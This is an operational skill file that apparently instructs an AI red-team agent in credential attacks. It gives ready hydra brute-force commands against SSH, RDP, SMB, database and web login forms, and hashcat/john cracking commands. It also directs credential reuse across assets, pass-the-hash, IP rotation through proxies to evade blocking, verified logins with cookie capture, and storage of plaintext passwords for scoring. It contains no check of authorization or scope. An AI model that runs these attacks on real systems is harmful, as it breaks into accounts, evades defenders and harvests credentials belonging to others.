---
name: credential-attack
description: "Credential attacks: online weak-password brute force (hydra) and offline hash cracking (hashcat/john), covering SSH/FTP/RDP/SMB/databases/web admin panels"
whenToUse: "A login entry point was found (web admin panel/SSH/FTP/RDP/SMB/MySQL/MSSQL/Redis) and credentials must be tried; or a hash/ciphertext is in hand and the plaintext must be recovered"
role: exploit
enabled: true
---

# Credential attacks (online brute force + offline cracking)

One of the two most reliable ways to "obtain account access" in a red-team engagement (the other is plaintext credentials from configuration or source leaks).
**This skill only gets the password guessed**; once guessed, you must use the `browser-automation` / `kimi-webbridge` skills to
**log in once in a real browser** before account access counts (red line: credentials alone do not mean account access).

## Local tools

| Tool | Path | Version | Purpose |
| --- | --- | --- | --- |
| **hydra** | `/usr/bin/hydra` | 9.7 | Online brute force, 50+ protocols |
| **hashcat** | `/usr/bin/hashcat` | 7.1.2 | Offline hash cracking (GPU/CPU) |
| **john** | `/usr/sbin/john` | - | Offline cracking (auto format detection, simple setup) |

Wordlists: `/usr/share/wordlists/` (including `rockyou.txt`, needs gunzip), `/usr/share/seclists/Passwords/`.
**When rockyou is missing, decompress it first**: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz` (authorization required; if not available use one from seclists).

## 1. Online brute force (hydra)

### General syntax
```bash
hydra -L users.txt -P pass.txt <protocol>://<target>[:port] [module params] -t <concurrency> -f -o runs/hydra-<target>.txt
```
- `-L` username wordlist / `-l` single username; `-P` password wordlist / `-p` single password
- `-t` concurrency (**default 16, do not exceed 16**; most services lock accounts or block the IP)
- `-f` stop after the first hit (avoids locking the account)
- `-o` output into `runs/` (the report depends on it for reproduction)
- `-V` show every attempt (debugging only; do not enable for real runs)

### Per-protocol examples
```bash
# SSH
hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f -o runs/hydra-ssh-10.0.0.5.txt

# RDP (note: concurrency must be low, Windows locks accounts)
hydra -L users.txt -P pass.txt rdp://10.0.0.6 -t 2 -f -o runs/hydra-rdp-10.0.0.6.txt

# SMB
hydra -L users.txt -P pass.txt smb://10.0.0.7 -t 4 -f

# FTP
hydra -L users.txt -P pass.txt ftp://10.0.0.8 -t 6 -f

# MySQL
hydra -L users.txt -P pass.txt mysql://10.0.0.9 -t 4 -f

# MSSQL
hydra -L users.txt -P pass.txt mssql://10.0.0.10 -t 4 -f

# Web form login (POST) - most common
hydra -L users.txt -P pass.txt target.example.com http-post-form \
  "/admin/login.jsp:username=^USER^&password=^PASS^:F=invalid username or password" -t 8 -f -o runs/hydra-web-admin.txt

# Web form (with extra headers/HTTPS)
hydra -L users.txt -P pass.txt -s 443 -S target.example.com http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=invalid:H=Cookie: JSESSIONID=xxx" -t 8 -f
```

### Judging success and failure on web form brute force (critical)
The third segment of `http-post-form` has the form `"<path>:<POST body>:<failure condition>"`; **the failure condition must be exact**, otherwise you get mass false positives:
- `F=<failure marker string>`: the string appearing in the response means **failure** (recommended, most robust)
- `S=<success marker string>`: the string appearing in the response means **success** (use when the response has no consistent failure text)
- First send two manual requests (one wrong password, one correct password, or compare against a non-existent user) to **confirm the marker string is unique**, then run the brute force.
- With a captcha / image code / slider: first check whether it can be bypassed (fixed captcha, captcha not validated, client-side only); if not, **do not force the brute force** (the `browser-automation` skill allows a limited number of captcha-bearing attempts) - pivot instead.

### Wordlist priority (the key to saving time)
1. **Targeted small wordlists** (highest hit rate): organization name/brand/domain/year combinations, e.g. `<company>@2026`, `Admin@123`, `<domain>2026`;
   build them on the fly from the title/organization information in `redteam_asset_query`.
2. **Default credential wordlists**: product defaults (`admin/admin`, `tomcat/tomcat`, `weblogic/weblogic1`, `sa/sa`);
   see the nuclei templates `http/default-logins/` (307 of them), and **check `redteam_poc_search` first**.
3. **Common weak passwords TOP lists**: the 10-million / top-100 lists under `/usr/share/seclists/Passwords/Common-Credentials/`.
4. Generic large wordlists (rockyou) last - slow and noisy.

### Where usernames come from
- Web admin panels: error messages, default accounts inside JS, `createBy` returned by APIs, login page hints, `robots.txt`, employee email prefixes;
- When directory brute force hits `/admin`, try `admin`, `administrator`, `system`, `test`, `guest` first;
- Once one credential is obtained, move to **credential reuse** (below); it is far faster than brute force.

## 2. Offline cracking (hashcat / john)

Once you have hashes/ciphertext (databases, config files, `/etc/shadow`, web application databases), crack offline: **no traffic is generated on the target side**, far safer than online brute force.

```bash
# 1) Identify the hash type first
hashcat --identify hashes.txt

# 2) NTLM (Windows)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -O -w 3

# 3) NetNTLMv2 (captured by Responder)
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt

# 4) MD5 / SHA1 (web application databases)
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 100 hashes.txt /usr/share/wordlists/rockyou.txt

# 5) bcrypt (WordPress / PHP)
hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt

# 6) Add rules (magnify the wordlist 10x; best value for effort)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 7) Mask attack (known password policy, e.g. 8 digits + an uppercase letter)
hashcat -m 1000 hashes.txt -a 3 '?u?l?l?l?l?d?d?d?d'
```

```bash
# john: format detection is effortless; configuration lives in ~/.john/john.conf
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

**Note**: this machine may have no GPU, so `hashcat` on CPU is slow - prefer rules plus small wordlists, or store the hashes under `runs/` for later;
**do not burn hours on cracking**; if it does not crack, use the hash directly (Pass-the-Hash, see the `lateral-movement` skill).

## 3. Credential reuse (far faster than brute force; do it first)

After obtaining any credential pair, **try it laterally first** instead of rushing to crack the next one:
1. Check existing credentials with `redteam_credential_list` (including username/password/source);
2. Try the same password against: other instances of the same product, admin consoles of other assets, SSH/RDP/SMB/databases, VPN/bastion hosts/ops platforms;
3. Use the username pattern (`first.last`, employee ID, email prefix) together with the known password against other users of the same system;
4. Reuse hashes directly: PtH / Pass-the-Key (skill `lateral-movement`).

## 4. Discipline and boundaries (mandatory)

1. **Check the database first**: `redteam_credential_list` / `redteam_asset_query` - do not brute force the same entry point twice (inspect the reason for anything with `blocked_count>0`).
2. **Account-lockout risk**: rate-limit strictly for Windows (RDP/SMB) and OA/domain accounts: `-t 2` (Windows), `-t 4` (SSH/FTP),
   wordlists on the order of a hundred entries at most; **stop after 5 consecutive failures on the same account**, switch accounts or targets - locking an account destroys the entry point.
3. **More than 3 cumulative blocks on the same target -> abandon** (`redteam_asset_test` status=abandoned + blocked=true).
4. **Reduce noise via a proxy**: use the `cn-proxy-pool` skill to rotate the egress IP for web form brute force; intranet targets go through the suo5 tunnel.
5. **Prefer fscan inside an intranet**: hand bulk weak-password sweeps of intranet segments to the `fscan-intranet` skill (28 service types brute forced in one pass);
   use hydra for protocols fscan does not cover or for single points needing fine control.

## 5. Output and persistence (mandatory)

1. **Call `redteam_credential_add` for every hit immediately**:
   - `username`, **plaintext in `secret_value`** (the panel shows it directly, making reuse easy), `source` (`weak-password`/`default-password`/`credential-reuse`/`leak`/`offline-crack`),
     `tool` (the literal command text, e.g. `hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f`), `secret_ref` (evidence file path such as `runs/hydra-ssh-10.0.0.5.txt`).
2. **Account access only scores after a verified login**: log in once for real against the web admin panel with `browser-automation` / `kimi-webbridge`
   (open the login page -> fill in the credentials -> confirm entry into the console -> record page title/menu/current user -> capture the Cookie as evidence) ->
   `redteam_access_add` (`method=web-login`) -> `redteam_score_hit` (`web-app` 10 points / `web-app` 20 points,
   `evidence` states "asset | admin console using tomcat/Tomcat@2024").
   **If the login fails, record one blocker line in `redteam_asset_test`'s `test`** (hash uncracked/second factor required/source IP restricted/account disabled) and do not score.
3. **Account access is capped per service**: the same asset and port scores once; obtaining administrator is the maximum for that service - do not farm multiple accounts on the same service.
4. `redteam_chain_add` for each key action: `stage_code=internet` (or `internal`),
   `tool` holds the actual command, `result` holds the output summary (e.g. `ssh 10.0.0.5 logged in as root/Root@123, uid=0(root)`).
5. Always keep hash files and cracking results under `runs/`.
